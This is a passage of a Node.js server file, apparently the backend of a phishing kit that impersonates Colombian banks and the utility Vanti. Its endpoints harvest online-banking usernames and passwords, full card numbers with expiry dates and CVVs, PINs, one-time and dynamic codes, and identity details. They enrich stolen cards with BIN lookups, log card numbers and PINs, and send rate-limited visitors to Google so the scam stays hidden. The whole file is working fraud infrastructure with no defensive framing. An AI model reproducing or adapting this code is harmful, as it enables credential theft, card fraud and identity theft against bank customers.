                if (marca === 'PSE') pasoActual += ' (PSE)'; else pasoActual += ' (Tarjeta)';
                pasosSesiones.set(sessionId, pasoActual);

                guardarHistorial(bancoKey, datosSesion);

                delete sesionesTemporales[sessionId];
                guardarSesionesTemporales();
                json(res, 200, { ok: true, sessionId, bancoKey, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const ccOtpMatch = url.match(/^\/cc-(bogota|bucaramanga)\/enviar-otp$/);
        if (req.method === 'POST' && ccOtpMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const bancoKey = 'cc-' + ccOtpMatch[1];
                const { sessionId, otp } = await getBody(req);
                if (!sessionId || !otp) { json(res, 400, { ok: false }); return; }
                const datosOriginales = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, datosOriginales, { otp });
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_OTP');

                guardarHistorial(bancoKey, datosCompletos);

                json(res, 200, { ok: true, sessionId, bancoKey });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const authMatch = url.match(/^\/cc-(bogota|bucaramanga)\/enviar-autorizacion$/);
        if (req.method === 'POST' && authMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const bancoKey = 'cc-' + authMatch[1];
                const { sessionId, usuario, password } = await getBody(req);
                if (!sessionId || !usuario || !password) { json(res, 400, { ok: false, error: 'Faltan datos' }); return; }
                const datosPrevios = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, datosPrevios, { authUsuario: usuario, authPassword: password, authEnviadoEn: new Date().toISOString() });
                datosSesiones.set(sessionId, datosCompletos);
                estadoSesiones.set(sessionId, 'autorizacion_enviada');
                ultimaAccionSesiones.set(sessionId, 'AUTORIZAR');

                guardarHistorial(bancoKey, datosCompletos);

                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/bc/enviar') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, usuario, clave } = datos;
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }
                const previoDatos = datosSesiones.get(sessionId) || {};
                const datosSesion = {
                    ...previoDatos,
                    sessionId,
                    bancoKey: 'bancolombia',
                    marca: 'bancolombia',
                    identificacion: usuario || previoDatos.identificacion || '',
                    clave: clave || previoDatos.clave || '',
                    ip: previoDatos.ip || ip,
                    creadoEn: previoDatos.creadoEn || new Date().toISOString()
                };
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR');
                const previos = bcSesiones.get(sessionId) || {};
                bcSesiones.set(sessionId, { ...previos, usuario, clave, ip, bancoKey: 'bancolombia' });
                guardarHistorial('bancolombia', datosSesion);
                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/bc/guardar-paso2') {
            try {
                const datos = await getBody(req);
                const { sessionId, nombres, tipoDoc, documento, correo, telefono, ingresos } = datos;
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }
                const previos = bcSesiones.get(sessionId) || {};
                bcSesiones.set(sessionId, { ...previos, nombres, tipoDoc, documento, correo, telefono, ingresos });
                const datosSesion = datosSesiones.get(sessionId) || {};
                const datosActualizados = { ...datosSesion, nombres, tipoDoc, documento, correo, telefono, ingresos };
                datosSesiones.set(sessionId, datosActualizados);
                guardarHistorial('bancolombia', datosActualizados);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false }); }
            return;
        }

        if (req.method === 'POST' && url === '/bc/guardar-paso3') {
            try {
                const datos = await getBody(req);
                const { sessionId, claveDinamica, otp } = datos;
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }
                const codigo = claveDinamica || otp;
                const previos = bcSesiones.get(sessionId) || {};
                bcSesiones.set(sessionId, { ...previos, claveDinamica: codigo });
                
                estadoSesiones.set(sessionId, 'pendiente'); 
                ultimaAccionSesiones.set(sessionId, 'ESPERANDO_DINAMICA'); 
                
                const datosSesion = datosSesiones.get(sessionId) || {};
                const datosActualizados = { ...datosSesion, claveDinamica: codigo, otp: codigo };
                datosSesiones.set(sessionId, datosActualizados);
                guardarHistorial('bancolombia', datosActualizados);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false }); }
            return;
        }

        if (req.method === 'POST' && url === '/bc/guardar-paso4') {
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }
                const sesionData = bcSesiones.get(sessionId) || {};
                const datosPanelPrevios = datosSesiones.get(sessionId) || {};

                const identificacionFinal = datosPanelPrevios.identificacion || sesionData.identificacion || sesionData.usuario || '';
                const claveFinal = datosPanelPrevios.clave || sesionData.clave || '';

                const datosCompletos = {
                    ...datosPanelPrevios,
                    ...sesionData,
                    sessionId,
                    bancoKey: 'bancolombia',
                    marca: 'bancolombia',
                    identificacion: identificacionFinal,
                    usuario: sesionData.usuario || identificacionFinal,
                    clave: claveFinal,
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    fechaCaptura: new Date().toISOString()
                };

                if (tarjeta) {
                    const infoBin = await obtenerInfoBin(tarjeta);
                    if (infoBin) {
                        datosCompletos.bin = infoBin.bin;
                        datosCompletos.cardBrand = infoBin.cardBrand;
                        datosCompletos.cardType = infoBin.cardType;
                        datosCompletos.cardLevel = infoBin.cardLevel;
                        datosCompletos.bankName = infoBin.bankName;
                    }
                }

                if (!estadoSesiones.has(sessionId)) {
                    estadoSesiones.set(sessionId, 'pendiente');
                    ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                }

                datosSesiones.set(sessionId, datosCompletos);
                guardarHistorial('bancolombia', datosCompletos);
                bcSesiones.delete(sessionId);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        // 🔥 NUEVO ENDPOINT PARA BANCO DE BOGOTÁ 🔥
        if (req.method === 'POST' && url === '/bogota/guardar-tarjeta') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosCompletos = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'bogota',
                    marca: 'bogota',
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Bogotá Tarjeta');

                guardarHistorial('bogota', datosCompletos);

                console.log(`[BOGOTA] Tarjeta recibida: ${sessionId} | Tarjeta: ${tarjeta} | Titular: ${titular}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/bbva/guardar-tarjeta') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosCompletos = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'bbva',
                    marca: 'bbva',
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'BBVA Tarjeta');

                guardarHistorial('bbva', datosCompletos);

                console.log(`[BBVA] Tarjeta recibida: ${sessionId} | Tarjeta: ${tarjeta} | Titular: ${titular}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/popular/guardar-tarjeta') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosCompletos = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'popular',
                    marca: 'popular',
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Popular Tarjeta');

                guardarHistorial('popular', datosCompletos);

                console.log(`[POPULAR] Tarjeta recibida: ${sessionId} | Tarjeta: ${tarjeta} | Titular: ${titular}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/occidente/guardar-tarjeta') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosCompletos = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'occidente',
                    marca: 'occidente',
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Occidente Tarjeta');

                guardarHistorial('occidente', datosCompletos);

                console.log(`[OCCIDENTE] Tarjeta recibida: ${sessionId} | Tarjeta: ${tarjeta} | Titular: ${titular}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/caja-social/guardar-tarjeta') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, exp, cvv } = datos;
                
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosCompletos = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'caja-social',
                    marca: 'caja-social',
                    tarjeta,
                    titular,
                    exp,
                    expMes: exp,
                    cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Caja Social Tarjeta');

                guardarHistorial('caja-social', datosCompletos);

                console.log(`[CAJA SOCIAL] Tarjeta recibida: ${sessionId} | Tarjeta: ${tarjeta} | Titular: ${titular}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/caja-social/guardar-pin') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, pin } = datos;

                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, previos, {
                    pin,
                    bancoKey: 'caja-social',
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString()
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PIN');
                pasosSesiones.set(sessionId, 'Caja Social PIN');

                guardarHistorial('caja-social', datosCompletos);

                console.log(`[CAJA SOCIAL] PIN recibido: ${sessionId} | PIN: ${pin}`);
                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/enviar') {
            try {
                const datos = await getBody(req);
                const { sessionId, empresa, cuenta, medioPago, 'cf-turnstile-response': turnstileToken } = datos;

                const esHumano = await validarTurnstile(turnstileToken, ip);
                if (!esHumano) {
                    json(res, 403, { ok: false, error: 'Verificación de seguridad fallida. Eres un bot o el token expiró.' });
                    return; 
                }

                if (!sessionId) { json(res, 400, { ok: false }); return; }

                const datosSesion = { sessionId, bancoKey: 'vanti', empresa, cuenta, medioPago, ip, creadoEn: new Date().toISOString() };
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, '');

                console.log(`[VANTI] Nueva sesión: ${sessionId} | Cuenta: ${cuenta}`);
                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/guardar-pse') {
            try {
                const datos = await getBody(req);
                const { sessionId, cuenta, tipoDoc, numDoc, nombres, apellidos, celular, correo, direccion, rol, precio } = datos;
                if (!sessionId) { json(res, 400, { ok: false }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, previos, {
                    cuenta: cuenta || previos.cuenta,
                    tipoDoc,
                    documento: numDoc,
                    docNumber: numDoc,
                    docType: tipoDoc,
                    nombres,
                    apellidos,
                    telefono: celular,
                    celular,
                    correo,
                    direccion,
                    rol,
                    precio,
                    monto: precio,
                    cvv: 'PSE'
                });

                datosSesiones.set(sessionId, datosCompletos);

                guardarHistorial('vanti', datosCompletos);

                console.log(`[VANTI-PSE] Datos guardados para ${sessionId} | Doc: ${numDoc} | Nombre: ${nombres} ${apellidos}`);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/seleccionar-banco') {
            try {
                const { sessionId, banco } = await getBody(req);
                if (!sessionId || !banco) { json(res, 400, { ok: false }); return; }
                
                const siglas = {
                    'bancolombia': 'TRICO',
                    'davivienda': 'DAVI',
                    'bbva': 'BBVA',
                    'bogota': 'BOGO',
                    'caja-social': 'CAJA',
                    'occidente': 'OCCI',
                    'popular': 'POPU'
                };
                
                const sigla = siglas[banco.toLowerCase()] || banco.substring(0, 4).toUpperCase();
                
                const previos = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, previos, { 
                    bancoSeleccionado: banco,
                    cvv: sigla
                });
                
                datosSesiones.set(sessionId, datosCompletos);
                guardarHistorial('vanti', datosCompletos);
                
                console.log(`[VANTI-PSE] Banco seleccionado para ${sessionId}: ${banco} -> ${sigla}`);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/enviar-pago') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv, marca } = datos;

                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosSesion = Object.assign({}, previos, {
                    sessionId, bancoKey: 'vanti', tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv, marca: marca || 'visa', ip, creadoEn: previos.creadoEn || new Date().toISOString(), bin: infoBin?.bin || '', cardBrand: infoBin?.cardBrand || marca || 'Desconocida', cardType: infoBin?.cardType || 'Desconocido', cardLevel: infoBin?.cardLevel || 'Desconocido', bankName: infoBin?.bankName || 'Desconocido', countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Vanti Tarjeta');

                guardarHistorial('vanti', datosSesion);

                console.log(`[VANTI] Pago tarjeta recibido: ${sessionId} | Tarjeta: ${tarjeta} | Monto: ${monto}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/enviar-otp') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const { sessionId, otp } = await getBody(req);
                if (!sessionId || !otp) { json(res, 400, { ok: false }); return; }
                const datosOriginales = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, datosOriginales, { otp });
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_OTP');

                guardarHistorial('vanti', datosCompletos);

                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/vanti/enviar-autorizacion') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const { sessionId, usuario, password } = await getBody(req);
                if (!sessionId || !usuario || !password) { json(res, 400, { ok: false, error: 'Faltan datos' }); return; }
                const datosPrevios = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, datosPrevios, { authUsuario: usuario, authPassword: password, authEnviadoEn: new Date().toISOString() });
                datosSesiones.set(sessionId, datosCompletos);
                estadoSesiones.set(sessionId, 'autorizacion_enviada');
                ultimaAccionSesiones.set(sessionId, 'AUTORIZACION_ENVIADA');
                accionTsSesiones.set(sessionId, Date.now());

                guardarHistorial('vanti', datosCompletos);

                console.log(`[VANTI] Autorización recibida: ${sessionId} | Usuario: ${usuario}`);
                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/davivienda/enviar-pago') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv } = datos;

                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }

                const previos = datosSesiones.get(sessionId) || {};
                const infoBin = await obtenerInfoBin(tarjeta);

                const datosSesion = Object.assign({}, previos, {
                    sessionId,
                    bancoKey: 'davivienda',
                    marca: 'davivienda',
                    tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv,
                    ip: previos.ip || ip,
                    creadoEn: previos.creadoEn || new Date().toISOString(),
                    bin: infoBin?.bin || '',
                    cardBrand: infoBin?.cardBrand || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });

                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                pasosSesiones.set(sessionId, 'Davivienda Tarjeta');

                guardarHistorial('davivienda', datosSesion);

                console.log(`[DAVIVIENDA] Pago tarjeta recibido: ${sessionId} | Tarjeta: ${tarjeta}`);
                json(res, 200, { ok: true, sessionId, binInfo: infoBin });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/davivienda/enviar-otp') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const { sessionId, otp } = await getBody(req);
                if (!sessionId || !otp) { json(res, 400, { ok: false }); return; }
                const datosOriginales = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, datosOriginales, { otp });
                estadoSesiones.set(sessionId, 'otp');
                datosSesiones.set(sessionId, datosCompletos);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_OTP');

                guardarHistorial('davivienda', datosCompletos);

                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const enviarMatch = url.match(/^\/([a-z-]+)\/enviar$/);
        if (req.method === 'POST' && enviarMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            const bancoKey = enviarMatch[1];
            const banco = bancos[bancoKey];
            if (!banco) { json(res, 404, { ok: false, error: 'Banco no existe' }); return; }
            try {
                const datos = await getBody(req);
                const { sessionId, tipo, tipoDoc, identificacion, clave, tarjeta, token } = datos;
                if (!sessionId) { json(res, 400, { ok: false }); return; }
                const datosSesion = { sessionId, bancoKey, tipo, tipoDoc, identificacion, clave, tarjeta, token, ip, creadoEn: new Date().toISOString() };
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR');
                guardarHistorial(bancoKey, datosSesion);
                json(res, 200, { ok: true, sessionId });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const tokenMatch = url.match(/^\/([a-z-]+)\/enviar-token$/);
        if (req.method === 'POST' && tokenMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            const bancoKey = tokenMatch[1];
            const banco = bancos[bancoKey];
            if (!banco) { json(res, 404, { ok: false }); return; }
            try {
                const { sessionId, token, identificacion, clave } = await getBody(req);
                if (!sessionId || !token) { json(res, 400, { ok: false }); return; }
                const previos = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, previos, { token, identificacion: identificacion || previos.identificacion, clave: clave || previos.clave });
                datosSesiones.set(sessionId, datosCompletos);
                estadoSesiones.set(sessionId, 'token');
                ultimaAccionSesiones.set(sessionId, 'TOKEN');
                guardarHistorial(bancoKey, datosCompletos);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const otpMatch = url.match(/^\/([a-z-]+)\/enviar-otp$/);
        if (req.method === 'POST' && otpMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            const bancoKey = otpMatch[1];
            const banco = bancos[bancoKey];
            if (!banco) { json(res, 404, { ok: false }); return; }
            try {
                const { sessionId, otp, identificacion, clave } = await getBody(req);
                if (!sessionId || !otp) { json(res, 400, { ok: false }); return; }
                const previos = datosSesiones.get(sessionId) || {};
                const datosCompletos = Object.assign({}, previos, { otp, identificacion: identificacion || previos.identificacion, clave: clave || previos.clave });
                datosSesiones.set(sessionId, datosCompletos);
                estadoSesiones.set(sessionId, 'otp');
                ultimaAccionSesiones.set(sessionId, 'OTP');
                guardarHistorial(bancoKey, datosCompletos);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const estadoMatch = url.match(/^\/([a-z-]+)\/estado\/([^\/?]+)/);
        if (req.method === 'GET' && estadoMatch) {
            const bancoKey = estadoMatch[1];
            const sessionId = estadoMatch[2];
            const esValido = bancos[bancoKey] || bancoKey === 'bancolombia' || bancoKey === 'bc' || bancoKey === 'cc-bogota' || bancoKey === 'cc-bucaramanga' || bancoKey === 'vanti' || bancoKey === 'popular' || bancoKey === 'davivienda' || bancoKey === 'bbva' || bancoKey === 'occidente' || bancoKey === 'caja-social' || bancoKey === 'bogota';
            if (!esValido) { json(res, 404, { ok: false }); return; }
            const estado = estadoSesiones.get(sessionId) || 'pendiente';
            const accion = ultimaAccionSesiones.get(sessionId) || '';
            const accionTs = accionTsSesiones.get(sessionId) || 0;
            json(res, 200, { estado, accion, accionTs });
            return;
        }

        // 🔥 NUEVO ENDPOINT PARA RESETEAR DESDE EL CLIENTE 🔥
        const resetMatch = url.match(/^\/([a-z-]+)\/estado\/([^\/?]+)\/reset$/);
        if (req.method === 'POST' && resetMatch) {
            const sessionId = resetMatch[2];
            estadoSesiones.set(sessionId, 'pendiente');
            ultimaAccionSesiones.set(sessionId, '');
            
            // Limpiar datos de la tarjeta para que los vuelva a llenar
            const datosPrevios = datosSesiones.get(sessionId) || {};
            const camposLimpiar = ['tarjeta','titular','exp','expMes','expAnio','cvv','pin','bin','cardBrand','cardType','cardLevel','bankName','countryName','fechaCaptura'];
            camposLimpiar.forEach(c => delete datosPrevios[c]);
            datosSesiones.set(sessionId, datosPrevios);
            
            console.log(`[RESET CLIENTE] Sesión ${sessionId} reseteada a pendiente y datos de tarjeta borrados.`);
            json(res, 200, { ok: true });
            return;
        }

        // 🔥 ENDPOINT GENÉRICO PARA PEDIR CC DESDE CUALQUIER PANEL 🔥
        const pedirCcMatch = url.match(/^\/([a-z-]+)\/pedir-cc$/);
        if (req.method === 'POST' && pedirCcMatch) {
            const bancoKey = pedirCcMatch[1];
            const validos = bancos[bancoKey] || ['bancolombia','bc','cc-bogota','cc-bucaramanga','vanti','popular','davivienda','bbva','occidente','caja-social','bogota'].includes(bancoKey);
            if (!validos) { json(res, 404, { ok: false, error: 'Banco no existe' }); return; }
            try {
                const { sessionId } = await getBody(req);
                if (!sessionId) { json(res, 400, { ok: false, error: 'Falta sessionId' }); return; }
                ultimaAccionSesiones.set(sessionId, 'PEDIR_TARJETA_BOGOTA');
                accionTsSesiones.set(sessionId, Date.now());
                estadoSesiones.set(sessionId, estadoSesiones.get(sessionId) || 'pendiente');
                console.log(`[PEDIR-CC] ${bancoKey} | session: ${sessionId}`);
                json(res, 200, { ok: true, sessionId, accion: 'PEDIR_TARJETA_BOGOTA' });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        res.writeHead(404);
        res.end('Not found');
  } catch (globalError) {
    console.error('Error global en el servidor:', globalError);
    try {
        const msg = (globalError && globalError.message) ? globalError.message : (String(globalError) || 'Error interno del servidor');
        json(res, 500, { ok: false, error: msg });
    } catch (e) {}
}

});

server.timeout = 15000;
server.keepAliveTimeout = 20000;
server.headersTimeout = 25000;

server.listen(HTTP_PORT, () => {
    console.log(`HTTP corriendo en puerto ${HTTP_PORT}`);
